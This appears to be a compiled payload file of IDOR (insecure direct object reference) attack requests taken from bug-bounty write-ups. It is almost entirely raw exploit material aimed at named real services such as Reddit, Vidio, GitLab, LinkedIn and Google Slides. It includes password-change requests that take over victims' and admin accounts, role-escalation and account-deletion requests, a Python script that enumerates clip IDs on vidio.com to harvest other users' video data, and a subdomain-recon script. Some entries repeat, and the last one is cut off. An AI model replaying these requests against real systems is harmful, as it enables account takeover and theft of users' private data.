# Payloads — idor

_Verbatim payload / request patterns extracted from findings in this repo. Nothing invented._

## 1. IDOR in Stats API Endpoint Allows Viewing Equity or Net Profit of Any MT Account
- Source: `telegram writeups (verbatim excerpts)`

```
GET /v3/personal_area/stats/equity?time_range=365&accounts=xxx HTTP/2
Host: my.exness.com
Authorization: Bearer xyz
Content-Type: application/json
```

## 2. IDOR allows an attacker to modify the links of any user
- Source: `telegram writeups (verbatim excerpts)`

```
POST / HTTP/2
Host: gql.reddit.com
Content-Length: 62
Sec-Ch-Ua: ".Not/A)Brand";v="99", "Google Chrome";v="103", "Chromium";v="103"
X-Reddit-Loid:  * * ** * * * * * * * * * * ** * *  * * * * * * * * *  * * * * *  *
Sec-Ch-Ua-Mobile: ?0
Authorization: Bearer * * * * * * *  * * * * * * * * * * * * * * * * * * * * * * * * *  * * * * *  *
Content-Type: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/102.0.0.0 Safari/531.36
X-Reddit-Compression: 1
X-Reddit-Session:  * * * * * * * * *  * * * * *  * * * * * * * * * *  * * * * *  *
Sec-Ch-Ua-Platform: "Windows"
Accept: */*
Origin: https://www.reddit.com
Sec-Fetch-Site: same-site
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: https://www.reddit.com/
Accept-Encoding: gzip, deflate
Accept-Language: es-ES,es;q=0.9,en-US;q=0.8,en;q=0.7,bs;q=0.6,ja;q=0.5

{"id":"11a239b07f86","variables":{"username":"*********"}}
```

## 3. IDOR allows an attacker to modify the links of any user
- Source: `telegram writeups (verbatim excerpts)`

```
POST / HTTP/2
Host: gql.reddit.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:102.0) Gecko/20000101 Firefox/101.0
Accept: */*
Accept-Language: es-AR,es;q=0.8,en-US;q=0.5,en;q=0.3
Accept-Encoding: gzip, deflate
Content-Type: application/json
Content-Length: 173
X-Reddit-Loid: * * * * * * * * *  * * * * *  * * * * * * * * * *  * * * * *  *
X-Reddit-Session: * * * * * * * * *  * * * * *  * * * * * * * * * *  * * * * *  *
X-Reddit-Compression: 1
Origin: https://www.reddit.com
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-site
Authorization: Bearer * * * * * * * * *  * * * * *  * * * * * * * * * *  * * * * *  *
Referer: https://www.reddit.com/
Te: trailers

{"id":"c558e604581f","variables":{"input":{"socialLinks":[{"outboundUrl":"https://www.hackerone.com","title":"hacker","type":"CUSTOM","id":"* * * * * * * * *  * * * * *  * * * * * * * * * *  * * * * *  *"}]}}}
```

## 4. Broken Access Control (IDOR) & Credential Leak at Legacy API Video Transcode
- Source: `telegram writeups (verbatim excerpts)`

```
GET https://www.vidio.com/dashboard/videos/transcode_job_status.json?job_id={{job_id}}
Headers:
cookie: access_token={{access_token}}; remember_user_token={{remember_user_token}}; _vidio_session={{vidio_session}}
```

## 5. Broken Access Control (IDOR) & Credential Leak at Legacy API Video Transcode
- Source: `telegram writeups (verbatim excerpts)`

```
https://www.vidio.com/dashboard/videos/transcode_status.json?video_ids={{video_id}}
Headers:
cookie: access_token={{access_token}}; remember_user_token={{remember_user_token}}; _vidio_session={{vidio_session}}
```

## 6. Broken Access Control (IDOR) & Credential Leak at Legacy API Video Transcode
- Source: `telegram writeups (verbatim excerpts)`

```
import requests
import time
from random import randint
cookie = "access_token={{access_token}}; remember_user_token={{remember_user_token}}; _vidio_session={{_vidio_session}}"
x_api_key = "{{x_api_key}}"
def random_with_N_digits(n):
    range_start = 10**(n-1)
    # range_end = (10**n)-1
    range_end = 4000000
    return randint(range_start, range_end)
while True:
    t = time.localtime()
    current_time = time.strftime("%H:%M:%S", t)
    print(current_time)
    # Get random 7 digits clip_id
    clip_id = str(random_with_N_digits(7))
    url = "https://www.vidio.com/clips/" + clip_id + "/transcode_job.json"
    response = requests.get(
        url=url,
        headers={
            'cookie': cookie
        }
    )
    print("URL: " + url)
    print("Response: " + response.text + "\n")
    if response.status_code == 200:
        # Get transcode job status by job_id
        if response.json()['clip']['transcode_job_id'] != None:
            transcode_job_id = response.json()['clip']['transcode_job_id']
            url2 = "https://www.vidio.com/dashboard/videos/transcode_job_status.json?job_id=" + transcode_job_id
            response2 = requests.get(
                url=url2,
                headers={
                    'cookie': cookie
                }
            )
            print("URL: " + url2)
            print("Response: " + response2.text + "\n")
        # Get transcode status by video_ids
        if response.json()['clip']['video_id'] != None:
            video_id = str(response.json()['clip']['video_id'])
            url3 = "https://www.vidio.com/dashboard/videos/transcode_status.json?video_ids=" + video_id
            response3 = requests.get(
                url=url3,
                headers={
                    'cookie': cookie
                }
            )
            print("URL: " + url3)
            print("Response: " + response3.text + "\n")
        # Get video publish status (published or draft)
        if response.json()['clip']['video_id'] != None:
            video_id = str(response.json()['clip']['video_id'])
            url4 = "https://api.vidio.com/videos/" + video_id
            response4 = requests.get(
                url=url4,
                headers={
                    'cookie': cookie,
                    'x-api-key': x_api_key
                }
            )
            print("URL: " + url4)
            if response4.status_code == 404:
                print("Publish Status: Draft/ never published")
            else:
                video = response4.json()['videos'][0]
                print("Publish Status: " + str(video['published']))
                print("Title: " + video['title'])
                print("Publish Date: " + video['publish_date'])
    print("\n")
    time.sleep(60)
```

## 7. - **Author/Published (RSS):** kjulius / Wed, 07 Oct 2026 13:17:16 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
GET /api/<redacted>/appointments/{code}
DELETE /api/<redacted>/appointments/{code}
```

## 8. IDOR leads to Account Takeover of all users (ATO).
- Source: `telegram writeups (verbatim excerpts)`

```
GET /api/v1/user/profile?
user_id=273948261&auth_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWI
iOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.SflKxw
RJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c×tamp=1349328731
```

## 9. IDOR leads to Account Takeover of all users (ATO).
- Source: `telegram writeups (verbatim excerpts)`

```
GET /api/v1/user/profile?
user_id=273948262&auth_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ
zdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkF0dGVudG9yIiwiaWF0IjoxNjQ5MjQwNjcwL
CJleHAiOjE2NDkyNDExNzB9×tamp=1349328732
```

## 10. 1952771
- Source: `telegram writeups (verbatim excerpts)`

```
POST /_post/usuario_actualizar.php HTTP/1.1
Host: ████████
Cookie: ████
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:91.0) Gecko/██████ Firefox/91.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Referer: ████████
Content-Type: multipart/form-data; boundary=---------------------------297392175112058██████████7932062474594
Content-Length: 2851
Origin: ███████-Insecure-Requests: 1
Sec-Fetch-Dest: iframe
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Te: trailers
Connection: close

-----------------------------297392175112058█████████████7932062474594
Content-Disposition: form-data; name="nombre"

attacker
-----------------------------297392175112058████7932062474594
Content-Disposition: form-data; name="apellido"

attacker
-----------------------------297392175112058███████7932062474594
Content-Disposition: form-data; name="email"

████████████
-----------------------------297392175112058███████7932062474594
Content-Disposition: form-data; name="rut"


-----------------------------297392175112058███7932062474594
Content-Disposition: form-data; name="idProvincia"

0
-----------------------------297392175112058███7932062474594
Content-Disposition: form-data; name="idLocalidad"

0
-----------------------------297392175112058███████████7932062474594
Content-Disposition: form-data; name="optin[usuario_info_miroyalcanin]"

no
-----------------------------297392175112058███████████7932062474594
Content-Disposition: form-data; name="optin[usuario_info_miroyalcanin]"

si
-----------------------------297392175112058████████7932062474594
Content-Disposition: form-data; name="optin[usuario_info_marspetcare]"

no
-----------------------------297392175112058██████████7932062474594
Content-Disposition: form-data; name="optin[usuario_info_marspetcare]"

si
-----------------------------297392175112058████7932062474594
Content-Disposition: form-data; name="optin[usuario_investigaciones]"

no
-----------------------------297392175112058██████████7932062474594
Content-Disposition: form-data; name="optin[usuario_investigaciones]"

si
-----------------------------297392175112058███████7932062474594
Content-Disposition: form-data; name="optin[usuario_info_perros]"

no
-----------------------------297392175112058██████7932062474594
Content-Disposition: form-data; name="optin[usuario_info_perros]"

si
-----------------------------297392175112058████████7932062474594
Content-Disposition: form-data; name="optin[usuario_info_gatos]"

no
-----------------------------297392175112058███████████7932062474594
Content-Disposition: form-data; name="optin[usuario_info_gatos]"

si
-----------------------------297392175112058██████████████7932062474594
Content-Disposition: form-data; name="switch_pass"

off
-----------------------------297392175112058███7932062474594
Content-Disposition: form-data; name="ck_oldpass"

Password
-----------------------------297392175112058███████7932062474594
Content-Disposition: form-data; name="oldpass"


-----------------------------297392175112058████████████7932062474594
Content-Disposition: form-data; name="clave"


-----------------------------297392175112058█████████████7932062474594
Content-Disposition: form-data; name="clave2"


-----------------------------297392175112058███████████7932062474594
Content-Disposition: form-data; name="█████"

88796
-----------------------------297392175112058████████7932062474594--
```

## 11. Attacker is able to create,Edit & delete notes and leak the title of a victim's private personal snippet
- Source: `telegram writeups (verbatim excerpts)`

```
def noteables_for_type(noteable_type)
    case noteable_type
    when "issue"
      IssuesFinder.new(@current_user, project_id: @project.id).execute # rubocop: disable CodeReuse/Finder
    when "merge_request"
      MergeRequestsFinder.new(@current_user, project_id: @project.id).execute # rubocop: disable CodeReuse/Finder
    when "snippet", "project_snippet"
      SnippetsFinder.new(@current_user, project: @project).execute # rubocop: disable CodeReuse/Finder
    when "personal_snippet"
      PersonalSnippet.all
    else
      raise "invalid target_type '#{noteable_type}'"
    end
  end
```

## 12. Attacker is able to create,Edit & delete notes and leak the title of a victim's private personal snippet
- Source: `telegram writeups (verbatim excerpts)`

```
PUT /attacker/privateattackerproject/notes/8 HTTP/2
Host: gitlab-pentest2.example.com
<Rest of headers>

{"target_type":"issue","target_id":7,"note":{"note":"test2"}}
```

## 13. Attacker is able to create,Edit & delete notes and leak the title of a victim's private personal snippet
- Source: `telegram writeups (verbatim excerpts)`

```
PUT /attacker/privateattackerproject/notes/8 HTTP/2
Host: gitlab-pentest2.example.com
<Rest of headers>

{"target_type":"personal_snippet","target_id":3,"note":{"note":"test2"}}
```

## 14. How i Find IDOR lead to account takeover
- Source: `telegram writeups (verbatim excerpts)`

```
PUT/account/534 HTTP/2
Host: blackvirus.com
Cookie: XSRF-TOKEN=
eyJpdi161ntwcsszsbmdHTG1jdVRjK3dzMOVEMVESPSIsInZhbHVL1j123RHcDVCV2x6TjU2c3RshkJ DRAKSAU
RGEONRSFNDVO9OmjkywwerZ113THFWESOThyanRs5XpsNkxId3QWMHZIektycwtZYXdLCTZJR001bmJPkpU
GlwMXLlcms406g1wHhCcFpVLZYZWQvSVVSN1IwZkYzN2hJeExWbnAiLCJ EYWMIOLI3NjkxYz50GJmNzROO
YxYjcyMTMyNzFjNGVhZWUZNTJmNDU2Mzc3Njk1ZWVkNTkzZDUzNZd;bank-session=RyJpds161mp1R1RxUhXbLdUrKN]I4PWGRd2c9PSIsInZhbHVlijo:drzwzDlzalVqVExrH5swR3klajdeorcvN3ora25RRXBLSXLQWXZSTOSFUOLFT
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101
Firefox/115.0
Accept-Language: en-US, en:q=0.5
Accept-Encoding: gzip, deflate, br
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
X-Csrf-Token: fxtGSSLZZ5IPgXM9p8UpMG7j
X-Requested-With: XMLHttpRequest
Content-Length: 65
Referer: https://blackvirus.com/account
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Te: trailers
username=virus1&password=New_Password&confirm_password=New_Password
```

## 15. How i Find IDOR lead to account takeover
- Source: `telegram writeups (verbatim excerpts)`

```
PUT/account/535 HTTP/2
Host: blackvirus.com
Cookie: XSRF-TOKEN=
eyJpdi161ntwcsszsbmdHTG1jdVRjK3dzMOVEMVESPSIsInZhbHVL1j123RHcDVCV2x6TjU2c3RshkJ DRAKSAU
RGEONRSFNDVO9OmjkywwerZ113THFWESOThyanRs5XpsNkxId3QWMHZIektycwtZYXdLCTZJR001bmJPkpU
GlwMXLlcms406g1wHhCcFpVLZYZWQvSVVSN1IwZkYzN2hJeExWbnAiLCJ EYWMIOLI3NjkxYz50GJmNzROO
YxYjcyMTMyNzFjNGVhZWUZNTJmNDU2Mzc3Njk1ZWVkNTkzZDUzNZd;bank-session=RyJpds161mp1R1RxUhXbLdUrKN]I4PWGRd2c9PSIsInZhbHVlijo:drzwzDlzalVqVExrH5swR3klajdeorcvN3ora25RRXBLSXLQWXZSTOSFUOLFT
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101
Firefox/115.0
Accept-Language: en-US, en:q=0.5
Accept-Encoding: gzip, deflate, br
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
X-Csrf-Token: fxtGSSLZZ5IPgXM9p8UpMG7j
X-Requested-With: XMLHttpRequest
Content-Length: 65
Referer: https://blackvirus.com/account
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Te: trailers
username=virus2&password=New_Password&confirm_password=New_Password
```

## 16. Day 7 of 30 Days — 30 Vulnerability | IDOR (Insecure Direct Object Reference)
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/v1/orders HTTP/1.1
Host: join.nordvpn.com
Accept: application/json
Content-Type: application/json
Content-Length: 179
Connection: close
```

## 17. IDOR leading to Privilege Escalation!
- Source: `telegram writeups (verbatim excerpts)`

```
POST /login/changepassword HTTP/1.1
Host: redacted.com
Connection: close
Content-Length: 119
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/113.0.0.0 Safari/537.36
Content-Type: application/json;charset=UTF-8
Accept: application/json, text/plain, */*
uid: attacker@gmail.com
device: Web
sec-ch-ua-platform: "Windows"
Origin: https://www.redacted.com
Sec-Fetch-Site: same-site
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: https://www.redacted.com/
Accept-Encoding: gzip, deflate
Accept-Language: en-US,en;q=0.9
{"uid":null,"password":"newpassword","confirmpassword":"newpassword","dns":"www.redacted.com"}
```

## 18. IDOR leading to Privilege Escalation!
- Source: `telegram writeups (verbatim excerpts)`

```
POST /login/changepassword HTTP/1.1
Host: redacted.com
Connection: close
Content-Length: 119
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/113.0.0.0 Safari/537.36
Content-Type: application/json;charset=UTF-8
Accept: application/json, text/plain, */*
uid: victim@gmail.com
device: Web
sec-ch-ua-platform: "Windows"
Origin: https://www.redacted.com
Sec-Fetch-Site: same-site
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: https://www.redacted.com/
Accept-Encoding: gzip, deflate
Accept-Language: en-US,en;q=0.9
{"uid":null,"password":"newpassword","confirmpassword":"newpassword","dns":"www.redacted.com"}
```

## 19. IDOR leading to Privilege Escalation!
- Source: `telegram writeups (verbatim excerpts)`

```
HTTP/1.1 200 
Date: Sat, 20 May 2023 18:55:52 GMT
Content-Type: application/json;charset=UTF-8
Transfer-Encoding: chunked
Connection: close
Server: nginx/1.18.0
Vary: Origin
Vary: Access-Control-Request-Method
Vary: Access-Control-Request-Headers
Access-Control-Allow-Origin: *
{"msg":"200","uid":"victim@gmail.com","flag":"YES"}
```

## 20. IDOR leading to Privilege Escalation!
- Source: `telegram writeups (verbatim excerpts)`

```
POST /login/changepassword HTTP/1.1
Host: redacted.com
Connection: close
Content-Length: 119
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/113.0.0.0 Safari/537.36
Content-Type: application/json;charset=UTF-8
Accept: application/json, text/plain, */*
uid: admin@redacted.com
device: Web
sec-ch-ua-platform: "Windows"
Origin: https://www.redacted.com
Sec-Fetch-Site: same-site
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: https://www.redacted.com/
Accept-Encoding: gzip, deflate
Accept-Language: en-US,en;q=0.9
{"uid":null,"password":"newpassword","confirmpassword":"newpassword","dns":"www.redacted.com"}
```

## 21. Campaign Account Balance and History Disclosed in API Response
- Source: `telegram writeups (verbatim excerpts)`

```
GET /campaign-manager-api/campaignManagerAccounts/█████████████/accountCredits?q=account HTTP/2
Host: www.linkedin.com
```

## 22. The $1000 IDOR Hiding Behind a Shared AI Chat
- Source: `telegram writeups (verbatim excerpts)`

```
GET /api/backend/v1/sessions/{shared_chat_uuid}/user_feed HTTP/1.1
Host: [REDACTED-HOST]
Cookie: <ACCOUNT_A_SESSION>
```

## 23. The $1000 IDOR Hiding Behind a Shared AI Chat
- Source: `telegram writeups (verbatim excerpts)`

```
GET /repositories/{victim_repository_uuid}  -> 403 Forbidden
GET /skills/{victim_skill_uuid}/versions    -> 403 Forbidden
GET /skills/{victim_skill_uuid}/permissions -> 403 Forbidden
```

## 24. The $1000 IDOR Hiding Behind a Shared AI Chat
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/backend/v1/skills/{victim_skill_uuid}/diagram HTTP/1.1
Host: [REDACTED-HOST]
Cookie: <ACCOUNT_A_SESSION>
Content-Type: application/json
```

## 25. Deep Recon Leads to Unauthenticated Upload & IDOR — Rewarded with Bounty $$$
- Source: `telegram writeups (verbatim excerpts)`

```
#!/usr/bin/env bash
domain=$1
if ! [ $domain ]; then
  echo "[!] No target provided."
  echo ">> $0 <example.com>"
  exit 1
fi
subfinder -all -silent -d $domain -o subfinder.txt
findomain -t $domain -u findomain.txt
curl -s "https://crt.sh/?q=%25.${domain}&output=json" | jq -r '.[].name_value' | sed 's/\*\.//g' | anew crtsh_subs.txt
github-subdomains -d $domain -t <Your_Git_Hub_Token>-o github_subs.txt
amass enum -passive -norecursive -d $domain -o amass.txt
echo "$domain"|dnsgen - |tee dnsgen.txt
echo "$domain"|alterx |tee alterx.txt
puredns bruteforce resolvers.txt
cat subfinder.txt findomain.txt amass.txt dnsgen.txt crtsh_subs.txt
alterx.txt |uniq -u |tee subdaomins1.txt
```

## 26. 1000$ IDOR : Unauthorized Project Inclusion in Expense
- Source: `telegram writeups (verbatim excerpts)`

```
POST /hr/expenses/submission/submit HTTP/2 
Host: api.examfit.com 
Content-Type: application/json 
Authorization: Bearer [your_token_here]  
{     "fileIds": ["660ecac2e469dd1094a3ed50"],     "name": "test",     "type": "food",     "projectId": "651ac823c634d37bac8aa6b6", // Include disabled project ID here     "price": 50,     "date": "09/04/2024",     "message": "vff",     "isClientMeal": 0,     "externalGuests": [],     "taxes": [] }
```

## 27. $900 IDOR: Unauthorized Access to Form Attachments via Direct API
- Source: `telegram writeups (verbatim excerpts)`

```
GET /form_submission_value/{attachment_id}/attachments?attachment_name={attachment_name} HTTP/2
Host: api.examplecenter.com
Cookie: session=<viewer_session>
```

## 28. 🔓Critical IDOR Chain — Edit Any User’s Role, Activate/Deactivate Accounts, and Escalate Privileges
- Source: `telegram writeups (verbatim excerpts)`

```
async function getUserRoles(userId) {
    let userRolesData;
    await fetchData2(`${baseURL2}/identity-management/user-details/${userId}`, {}, {}, "GET").then(async (response) => {
      userRolesData = await response;
    });
    return userRolesData ? userRolesData.roles : [];
  }
```

## 29. 🔓Critical IDOR Chain — Edit Any User’s Role, Activate/Deactivate Accounts, and Escalate Privileges
- Source: `telegram writeups (verbatim excerpts)`

```
const payload = {
      user_id: userId,
      roles_to_be_added: rolesAdded,
      roles_to_be_removed: rolesRemoved,
      status: isActive ? "active" : "disabled"
    };
    try {
      const response = await fetchData2(`${baseURL2}/identity-management/update-user`, {}, {}, "POST", payload);
      const responseData = await response;
      console.log(responseData);
```

## 30. An IDOR lead joins any group makes me $2,500
- Source: `telegram writeups (verbatim excerpts)`

```
POST /GroupInvitations HTTP/1.1
Host: redacted.com
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:109.0) Gecko/20100101 Firefox/111.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Referer: https://redacted.com/GroupActivity
Content-Type: application/x-www-form-urlencoded
X-Xsrf-Token: 6c2be6f7-3880-4652-951b-9ef779f201d6
Content-Length: 37
Origin: https://redacted.com
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Te: trailers
Connection: close
GroupInvitations&action=A&c2mId=7069
```

## 31. How I accidentally found an IDOR bug in Google slides and rewarded **$3,133.70**
- Source: `telegram writeups (verbatim excerpts)`

```
POST /presentation/d/e/2QANgcCBH8YIx_f5yfCz0l5len6p5BDFsiROx_rcqbOqYgcByotn7pOpaS3kXb3YYffwepoOXCyzanE8ZCIw/submitquestion?includes_info_params=1 HTTP/1.1
Host: docs.google.com
Cookie: 
Content-Length: 84
Content-Type: application/x-www-form-urlencoded;charset=UTF-8
Accept: */*
Origin: https://docs.google.com
Referer: https://docs.google.com/presentation/d/e/2QANgcCBH8YIx_f5yfCz0l5len6p5BDFsiROx_rcqbOqYgcByotn7pOpaS3kXb3YYffwepoOXCyzanE8ZCIw/askquestion?seriesId=d90df436-a253-48a1-8aea-bf5c19761447
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Priority: u=1, i
Connection: keep-alive
seriesId=d90df436-a253-48a1-8aea-bf5c19761447&clientId=e5j7slqfku2&questionText=Test
```

## 32. Bug Bounty Hunter — Let’s Understand and Recognize IDOR Vulnerability / Part 1
- Source: `telegram writeups (verbatim excerpts)`

```
# First User
POST /accounts HTTP/1.1
Host: example.com
Content-Type: application/json
{
  "username": "user1",
  "password": "pass1"
}
# Second User
POST /accounts HTTP/1.1
Host: example.com
Content-Type: application/json
{
  "username": "user2",
  "password": "pass2"
}
```

## 33. Bug Bounty Hunter — Let’s Understand and Recognize IDOR Vulnerability / Part 1
- Source: `telegram writeups (verbatim excerpts)`

```
# Here you made a request to go to the second user's profile, 
# but you changed the id parameter to the first user's parameter
GET /account?id=user1 HTTP/1.1
Host: example.com
```

## 34. Bug Bounty Hunter — Let’s Understand and Recognize IDOR Vulnerability / Part 1
- Source: `telegram writeups (verbatim excerpts)`

```
# User A sends a request to delete his account as follows:
DELETE /accounts/userA HTTP/1.1
 Host: example.com
```

## 35. Bug Bounty Hunter — Let’s Understand and Recognize IDOR Vulnerability / Part 1
- Source: `telegram writeups (verbatim excerpts)`

```
GET /profile?id=userA HTTP/1.1
Host: example.com
# However, if there is an IDOR vulnerability, User A can manipulate the "id" 
# parameter to display another user's profile information, such as:
GET /profile?id=userB HTTP/1.1
Host: example.com
```

## 36. Bug Bounty Hunter — Let’s Understand and Recognize IDOR Vulnerability / Part 1
- Source: `telegram writeups (verbatim excerpts)`

```
# user "user1" sends a request to view his API key as follows:
GET /api-keys/user1 HTTP/1.1
Host: example.com
# Then user1 wants to see user2s api key instead of himself.
GET /api-keys/user2 HTTP/1.1
Host: example.com
```

## 37. Bug Bounty Hunter — Let’s Understand and Recognize IDOR Vulnerability / Part 1
- Source: `telegram writeups (verbatim excerpts)`

```
# "user1" sends a request to delete its API key as follows:
DELETE /api-keys/user1 HTTP/1.1
Host: example.com
# Then user1 wants to delete user2s api key instead of himself.
DELETE /api-keys/user2 HTTP/1.1
Host: example.com
```

## 38. Bug Bounty Hunter — Let’s Understand and Recognize IDOR Vulnerability / Part 1
- Source: `telegram writeups (verbatim excerpts)`

```
# "user1" sends a request like the following to generate an API key on behalf of another user, "user2"
POST /api-keys/user2 HTTP/1.1
Host: example.com
```

## 39. Bug Bounty Hunter — Let’s Understand and Recognize IDOR Vulnerability / Part 1
- Source: `telegram writeups (verbatim excerpts)`

```
# User A sends a request like below to view his own comment
GET /comments/123 HTTP/1.1
Host: example.com
# If IDOR is available, it can also display another user's comment.
GET /comments/456 HTTP/1.1
Host: example.com
```

## 40. Bug Bounty Hunter — Let’s Understand and Recognize IDOR Vulnerability / Part 1
- Source: `telegram writeups (verbatim excerpts)`

```
# User A sends a request like below to change the price of his product
PUT /products/123/price HTTP/1.1
Host: example.com
Content-Type: application/json
{
  "...": ...
  "price": 50
  "...": ...
}
# However, if there is an IDOR vulnerability, User B can send a request as follows to change the price of another user's product without permission.
PUT /products/456/price HTTP/1.1
Host: example.com
Content-Type: application/json
{
  "...": ...
  "price": 100
  "...": ...
}
```

## 41. Bug Bounty Hunter — Let’s Understand and Recognize IDOR Vulnerability / Part 1
- Source: `telegram writeups (verbatim excerpts)`

```
# User A sends a request like below to delete his own account
POST /users/delete/hacker_id HTTP/1.1
Host: example.com
Content-Type: application/json
Authorization: Bearer <access_token>
```

## 42. Bug Bounty Hunter — Let’s Understand and Recognize IDOR Vulnerability / Part 1
- Source: `telegram writeups (verbatim excerpts)`

```
# User B can send a request like below to delete another user's account
GET /users/delete/target_id HTTP/1.1
Host: example.com
Authorization: Bearer <access_token>
```

## 43. Bug Bounty Hunter — Let’s Understand and Recognize IDOR Vulnerability / Part 1
- Source: `telegram writeups (verbatim excerpts)`

```
# User A sends a request to get his album's data as follows
GET /api/albums?album_id=<album id> HTTP/1.1
Host: example.com
Authorization: Bearer <access_token>
# User B can send a request like below to get data of another users album without permission
GET /api/albums?account_id=<account id> HTTP/1.1
Host: example.com
Authorization: Bearer <access_token>
```

## 44. 1000$ IDOR : Unauthorized Project Inclusion in Expense
- Source: `telegram writeups (verbatim excerpts)`

```
POST /hr/expenses/submission/submit HTTP/2 
Host: api.examfit.com 
Content-Type: application/json 
Authorization: Bearer [your_token_here]  
{     "fileIds": ["660ecac2e469dd1094a3ed50"],     "name": "test",     "type": "food",     "projectId": "651ac823c634d37bac8aa6b6", // Include disabled project ID here     "price": 50,     "date": "09/04/2024",     "message": "vff",     "isClientMeal": 0,     "externalGuests": [],     "taxes": [] }
```

## 45. Bypassing an IDOR A couple of times — $$$$
- Source: `telegram writeups (verbatim excerpts)`

```
GET /api/v4/user/22652 HTTP/2
Host: redacted
Cookie: redacted
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:122.0) Gecko/20100101 Firefox/122.0
Accept: application/json, text/plain, */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Referer: https://redacted
X-Requested-With: XMLHttpRequest
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Te: trailers
```

## 46. Bypassing an IDOR A couple of times — $$$$
- Source: `telegram writeups (verbatim excerpts)`

```
PUT /api/v4/user/1 HTTP/2
Host: redacted
Cookie: redcated
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:122.0) Gecko/20100101 Firefox/122.0
Accept: application/json, text/plain, */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Referer: redacted
X-Requested-With: XMLHttpRequest
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Te: trailers
Content-Length: 12
_method=PATCH
```

## 47. Bypassing an IDOR A couple of times — $$$$
- Source: `telegram writeups (verbatim excerpts)`

```
PUT /api/v4/user/1?include=firstname%2Clastname%2CdisplayName%2Cemail%2Cimage%2CisMe HTTP/2
Host: redacted
Cookie: redacted
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:122.0) Gecko/20100101 Firefox/122.0
Accept: application/json, text/plain, */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Referer: redacted
X-Requested-With: XMLHttpRequest
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Te: trailers
Content-Length: 12
_method=PATCH
```

## 48. Bypassing an IDOR A couple of times — $$$$
- Source: `telegram writeups (verbatim excerpts)`

```
PUT /api/v4/user/1?include=firstname%2Clastname%2CdisplayName%2Cemail%2Cimage%2CisMe HTTP/2
Host: redacted
Cookie: redacted
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:122.0) Gecko/20100101 Firefox/122.0
Accept: application/json, text/plain, */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Referer: redacted
X-Requested-With: XMLHttpRequest
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Te: trailers
```

## 49. Bypassing an IDOR A couple of times — $$$$
- Source: `telegram writeups (verbatim excerpts)`

```
PUT /api/v4/user/ HTTP/2
Host: redacted
Cookie: redacted
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:122.0) Gecko/20100101 Firefox/122.0
Accept: application/json, text/plain, */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Referer: redacted
X-Requested-With: XMLHttpRequest
Content-Type: application/x-www-form-urlencoded;charset=UTF-8
Content-Length: 25
Origin: redacted
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Te: trailers
id=22652&firstname=testaq
```

## 50. Bypassing an IDOR A couple of times — $$$$
- Source: `telegram writeups (verbatim excerpts)`

```
PUT /api/v4/user/?include=email HTTP/2
Host: redacted
Cookie: redacted
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:122.0) Gecko/20100101 Firefox/122.0
Accept: application/json, text/plain, */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Referer: redacted
X-Requested-With: XMLHttpRequest
Content-Type: application/x-www-form-urlencoded;charset=UTF-8
